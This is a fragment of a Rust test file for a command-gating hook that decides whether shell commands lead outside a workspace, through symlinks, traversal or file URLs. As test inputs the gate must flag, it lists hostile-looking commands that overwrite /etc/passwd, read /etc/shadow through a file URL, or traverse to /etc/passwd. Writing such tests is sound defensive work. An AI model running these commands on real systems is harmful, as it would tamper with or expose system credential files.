    }
    out
}

fn push_ancestors(out: &mut Vec<String>, path: &str) {
    let mut rest = path.trim();
    while !rest.is_empty() && rest != "." && rest != ".." {
        remember_oracle(out, rest);
        let Some((parent, _)) = rest.rsplit_once('/') else {
            break;
        };
        if parent.is_empty() {
            break;
        }
        rest = parent;
    }
}

fn remember_oracle(out: &mut Vec<String>, path: &str) {
    let path = path.trim().trim_end_matches('/');
    if path.is_empty() || path == "~" || out.iter().any(|have| have == path) {
        return;
    }
    out.push(path.to_string());
    let expanded = expand_home(path);
    if expanded != path && expanded != "~" && !out.iter().any(|have| have == &expanded) {
        out.push(expanded);
    }
}

/// A hook whose folder is not a known workspace judges the command in the unknown folder, but the
/// command runs in the folder it reported, so a link there is met by the kernel. It counts as
/// leading out, also when the work budget is spent before those checks can run.

#[test]
fn a_link_in_the_reported_folder_leads_out_from_an_unknown_one() {
    in_linked_workspace(|root| {
        let unknown = crate::targets::UNKNOWN_WORKDIR.to_string();
        let _ctx = enter(PathCtx::new(Some(unknown.clone()), crate::pathctx::Root::Known(unknown), None));
        crate::pathctx::note_reported_cwd(Some(root.to_string()), true);
        for word in ["key", "rc", "out/hosts", "sub/../key"] {
            assert!(leads_out_through_a_link(word), "{word}");
        }
        for word in ["a.txt", "inner", "zz-missing", "sub"] {
            assert!(!leads_out_through_a_link(word), "{word}");
        }
        let cmd = "cat key";
        let explanation = crate::explain_with_coverage_at_level(cmd, None);
        let found = gate_kind(cmd, &explanation, &|_| false, &|_| false);
        assert!(matches!(found, GateKind::Boundary | GateKind::Opaque), "cat key was asked about as {found:?}");
        let _outer = crate::enter_classify_budget(cmd);
        while crate::cst::check::charge_classify_work(1) {}
        assert_eq!(gate_kind(cmd, &explanation, &|_| false, &|_| false), GateKind::Opaque, "spent budget");
    });
}

#[test]
fn urls_of_any_scheme_and_git_scp_remotes_do_not_trigger_boundary_gate() {
    let _ctx = enter(PathCtx::new(Some("/Users/me/proj".into()), crate::pathctx::Root::Unknown, None));
    for cmd in [
        "curl -X POST https://example.com", "curl -X POST ftp://example.com:8443/a/b", "curl -X POST s3://bucket/key",
        "wget --method=POST https://example.com/a/b", "open -e mailto:x@example.com", "git clone git@github.com:o/r",
    ] {
        let explanation = crate::explain_with_coverage_at_level(cmd, None);
        assert_eq!(gate_kind(cmd, &explanation, &|c| crate::is_safe_command(c), &|_| false), GateKind::NotYet, "{cmd}");
    }
    for cmd in [
        "curl -o /etc/passwd https://example.com",
        "curl file:///etc/shadow",
        "zzgatetool https://example.com/a/b",
        "zzgatetool blob:https://example.com/uuid",
        "zzgatetool PATH=~/.local/bin:/usr/bin",
        "zzgatetool host:/etc/passwd",
        "zzgatetool https://example.com/../../../etc/passwd",
    ] {
        let explanation = crate::explain_with_coverage_at_level(cmd, None);
        assert!(
            matches!(gate_kind(cmd, &explanation, &|c| crate::is_safe_command(c), &|_| false), GateKind::Boundary | GateKind::Opaque),
            "{cmd}"
        );
    }
}

#[test]
fn an_address_given_to_an_unknown_command_in_a_known_project_is_not_a_boundary() {
    let root = "/Users/me/proj".to_string();
    let _ctx = enter(PathCtx::new(Some(root.clone()), crate::pathctx::Root::Known(root), None));
    for cmd in ["zzgatetool https://example.com/a/b", "zzgatetool blob:https://example.com/uuid"] {
        let explanation = crate::explain_with_coverage_at_level(cmd, None);
        assert_eq!(gate_kind(cmd, &explanation, &|c| crate::is_safe_command(c), &|_| false), GateKind::NotYet, "{cmd}");
    }
}

/// The root is held as the disk has it, so a path spelled through a link to the project never
/// starts under it as written.
#[test]
fn a_link_is_met_in_a_project_named_through_a_link() {
    in_linked_workspace(|root| {
        let holder = tempfile::tempdir().expect("tempdir");
        let alias = holder.path().join("alias");
        std::os::unix::fs::symlink(root, &alias).expect("link to the workspace");
        let alias = alias.to_string_lossy().into_owned();
        in_project(alias.clone(), || {
            for word in ["key", "out/hosts"] {
                assert!(leads_out_through_a_link(&format!("{alias}/{word}")), "{word} under the link");
                assert!(leads_out_through_a_link(&format!("{root}/{word}")), "{word} under the folder");
            }
            assert!(!leads_out_through_a_link(&format!("{alias}/a.txt")));
        });
    });
}

#[test]
fn a_working_folder_that_is_a_link_out_of_the_project_leads_out() {
    in_linked_workspace(|root| {
        let _ctx = enter(PathCtx::new(Some(format!("{root}/out")), crate::pathctx::Root::Known(root.to_string()), None));
        assert!(leads_out_through_a_link("hosts"));
    });
}

#[cfg(target_os = "macos")]
#[test]
fn a_link_is_met_when_the_workspace_path_uses_the_private_firmlink_spelling() {
    in_linked_workspace(|root| {
        let short = crate::pathctx::system_spelling(root.to_string());
        if let Some(private) = ["/var/", "/tmp/"].iter().find(|p| short.starts_with(*p)).map(|_| format!("/private{short}")) {
            in_project(short.clone(), || {
                assert!(leads_out_through_a_link(&format!("{private}/key")), "key via /private spelling");
                assert!(leads_out_through_a_link(&format!("{private}/out/hosts")), "out/hosts via /private spelling");
                assert!(!leads_out_through_a_link(&format!("{private}/a.txt")), "ordinary file via /private spelling");
            });
        }
    });
}

#[test]
fn a_command_that_two_grants_together_approve_is_not_a_boundary() {
    assert_eq!(kind("rsync -a /opt/sc/a/ /srv/sc/b/"), GateKind::Opaque);
}
